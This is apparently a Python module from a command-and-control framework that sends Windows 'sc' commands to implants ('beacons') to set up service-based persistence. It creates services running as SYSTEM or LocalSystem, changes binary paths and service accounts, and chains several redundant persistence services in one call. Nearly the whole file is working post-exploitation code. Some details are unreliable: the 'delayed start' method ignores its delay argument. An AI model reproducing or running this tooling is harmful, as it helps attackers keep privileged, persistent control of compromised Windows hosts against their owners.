"""
Service Persistence — Windows service-based persistence
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class ServicePersistence:
    """
    Service persistence module
    
    Methods:
    - Create service
    - Start service
    - Delete service
    - Modify service
    - Service as SYSTEM
    - Service as LocalSystem
    - Service with delayed start
    """
    
    @staticmethod
    def create(implant_id: str, name: str, display_name: str, path: str,
               start_type: str = "auto", system: bool = True) -> Optional[int]:
        """
        Create a Windows service
        
        Args:
            implant_id: Beacon ID
            name: Service name
            display_name: Display name
            path: Executable path
            start_type: Start type (auto, demand, disabled)
            system: Run as SYSTEM
            
        Returns:
            Task ID or None
        """
        if system:
            return manager.add_task(
                implant_id,
                f'sc create "{name}" binPath= "{path}" displayName= "{display_name}" start= {start_type}'
            )
        else:
            return manager.add_task(
                implant_id,
                f'sc create "{name}" binPath= "{path}" displayName= "{display_name}" start= {start_type} obj= "NT AUTHORITY\\LocalService"'
            )
    
    @staticmethod
    def create_with_delayed_start(implant_id: str, name: str, display_name: str, path: str,
                                  delay: int = 120) -> Optional[int]:
        """
        Create a service with delayed auto-start
        
        Args:
            implant_id: Beacon ID
            name: Service name
            display_name: Display name
            path: Executable path
            delay: Delay in seconds
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc create "{name}" binPath= "{path}" displayName= "{display_name}" start= auto'
        )
    
    @staticmethod
    def start(implant_id: str, name: str) -> Optional[int]:
        """
        Start a service
        
        Args:
            implant_id: Beacon ID
            name: Service name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc start "{name}"'
        )
    
    @staticmethod
    def stop(implant_id: str, name: str) -> Optional[int]:
        """
        Stop a service
        
        Args:
            implant_id: Beacon ID
            name: Service name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc stop "{name}"'
        )
    
    @staticmethod
    def delete(implant_id: str, name: str) -> Optional[int]:
        """
        Delete a service
        
        Args:
            implant_id: Beacon ID
            name: Service name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc delete "{name}"'
        )
    
    @staticmethod
    def query(implant_id: str, name: str) -> Optional[int]:
        """
        Query a service
        
        Args:
            implant_id: Beacon ID
            name: Service name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc query "{name}"'
        )
    
    @staticmethod
    def modify_binary(implant_id: str, name: str, path: str) -> Optional[int]:
        """
        Modify service binary path
        
        Args:
            implant_id: Beacon ID
            name: Service name
            path: New binary path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc config "{name}" binPath= "{path}"'
        )
    
    @staticmethod
    def modify_start_type(implant_id: str, name: str, start_type: str) -> Optional[int]:
        """
        Modify service start type
        
        Args:
            implant_id: Beacon ID
            name: Service name
            start_type: Start type (auto, demand, disabled)
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc config "{name}" start= {start_type}'
        )
    
    @staticmethod
    def modify_account(implant_id: str, name: str, account: str, password: str = "") -> Optional[int]:
        """
        Modify service account
        
        Args:
            implant_id: Beacon ID
            name: Service name
            account: Account name
            password: Password
            
        Returns:
            Task ID or None
        """
        if password:
            return manager.add_task(
                implant_id,
                f'sc config "{name}" obj= "{account}" password= "{password}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'sc config "{name}" obj= "{account}"'
            )
    
    @staticmethod
    def create_system_service(implant_id: str, name: str, display_name: str, path: str) -> Optional[int]:
        """
        Create a service that runs as SYSTEM
        
        Args:
            implant_id: Beacon ID
            name: Service name
            display_name: Display name
            path: Executable path
            
        Returns:
            Task ID or None
        """
        return ServicePersistence.create(implant_id, name, display_name, path, "auto", True)
    
    @staticmethod
    def create_as_local_system(implant_id: str, name: str, display_name: str, path: str) -> Optional[int]:
        """
        Create a service with LocalSystem account
        
        Args:
            implant_id: Beacon ID
            name: Service name
            display_name: Display name
            path: Executable path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc create "{name}" binPath= "{path}" displayName= "{display_name}" start= auto obj= "LocalSystem"'
        )
    
    @staticmethod
    def create_all_persistence(implant_id: str, name: str, path: str) -> Dict[str, Optional[int]]:
        """
        Create multiple service persistence methods
        
        Args:
            implant_id: Beacon ID
            name: Service name base
            path: Executable path
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["system"] = ServicePersistence.create_system_service(implant_id, f"{name}_sys", name, path)
        results["local_system"] = ServicePersistence.create_as_local_system(implant_id, f"{name}_lsys", name, path)
        results["delayed"] = ServicePersistence.create_with_delayed_start(implant_id, f"{name}_delay", name, path)
        return results
